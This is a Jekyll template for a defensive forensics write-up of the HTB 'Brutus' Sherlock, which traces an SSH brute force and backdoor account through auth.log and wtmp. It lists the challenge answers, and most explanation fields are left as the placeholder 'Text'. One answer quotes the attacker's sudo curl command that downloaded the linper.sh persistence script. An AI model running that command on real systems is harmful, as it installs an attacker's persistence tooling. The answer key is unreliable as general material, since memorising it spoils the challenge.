---
layout: writeup
title: "Brutus — HTB Sherlock Writeup"
name: "Brutus"
category: "DFIR"
difficulty: "Very Easy"
platform: "HTB"
os: "Linux"
reading_time: 10
date: "2026-07-11 14:48:15 -04:00"
image: "/assets/images/writeups/brutus/brutus.png"
description: "An in-depth investigation of the Brutus sherlock from HackTheBox (HTB)"

#stuff
summary: |
         In this Sherlock, you will familiarize yourself with Unix auth.log and wtmp logs. We'll explore a scenario where a Confluence server was brute-forced via its SSH service. After gaining access to the server, the attacker performed additional activities, which we can track using auth.log. Although auth.log is primarily used for brute-force analysis, we will delve into the full potential of this artifact in our investigation, including aspects of privilege escalation, persistence, and even some visibility into command execution.

#stuff
overview_title: "Blind Analysis"
overview:
  - |
    Brutus is a HTB sherlock where an attacker bruteforced a server. The main artifacts are auth.log (records authentication events and some other privileged commands ran), wtmp (a binary record of login sessions) and utmp.py. Since the attack included a brute force attempt, we should expect to see multiple failed authentication events in a short time frame. That is because a brute force attempt is basically someone just running a tool that guesses multiple passwords against a certain account or system. Brute forcing does not apply to only passwords.
  - |
    First, I ran the command cat auth.log |wc -l to see how big the file was, it gave out 385 lines. In order to get an idea of what the file contained without overflooding my screen with 300+ lines, I ran the command head -n 220 auth.log |tail -n 50. This resulted in it showing lines 170-220 of the file (around the middle). I also ran head -n 1 auth.log and tail -n 1 auth.log to see the earliest and latest timestamps and found that all events happened on March 6, between 06:18:01 and 06:41:01.
  - |
    Text

#stuff
side_notes:
  - |
    Text
  - |
    Text
  - |
    Text

#stuff
cards:
  card1:
    card_title: "question 01"
    question: "what is the ip address used by the attacker to carry out a brute force attack?"
    answer: "65.2.161.68"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text
      Text

  card2:
    card_title: "question 02"
    question: "the bruteforce attempts were successful and attacker gained access to an account on the server. what is the username of the account?"
    answer: "root"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text
      Text

  card3:
    card_title: "question 03"
    question: "identify the utc timestamp when the attacker logged in manually to the server and established a terminal session to carry out their objectives. the login time will be different than the authentication time, and can be found in the wtmp artifact"
    answer: "2024-03-06 06:32:45"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text
      Text

  card4:
    card_title: "question 04"
    question: "ssh login sessions are tracked and assigned a session number upon login. what is the session number assigned to the attacker's session for the user account from questions 2?"
    answer: "37"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text
      Text

  card5:
    card_title: "question 05"
    question: "the attacker added a new user as part of their persistence strategy on the server and gave this new user account higher privileges. what is the name of this account?"
    answer: "cyberjunkie"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text
      Text

  card6:
    card_title: "question 06"
    question: "what is the mitre att&ck sub-technique id used for persistence by creating a new account?"
    answer: "t1136.001"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text
      Text

  card7:
    card_title: "question 07"
    question: "what time did the attacker's first ssh session end according to auth.log?"
    answer: "2024-03-06 06:37:24"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text
      Text

  card8:
    card_title: "question 08"
    question: "the attacker logged into their backdoor account and utilized their higher privileges to download a script. what is the full command executed using sudo?"
    answer: "/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh"
    explanation: |
                 Text
    terminal_title: "Text"
    terminal_code1: "Text"
    terminal_output1: |-
      Text
      Text

#stuff
notes:
  - |
    Text
  - |
    Text
  - |
    Text

#stuff
configure:
  prompt: ">"

#<img src="/assets/images/writeups/brutus/brutus.png loading="lazy">
---
{% include writeup-data.html %}
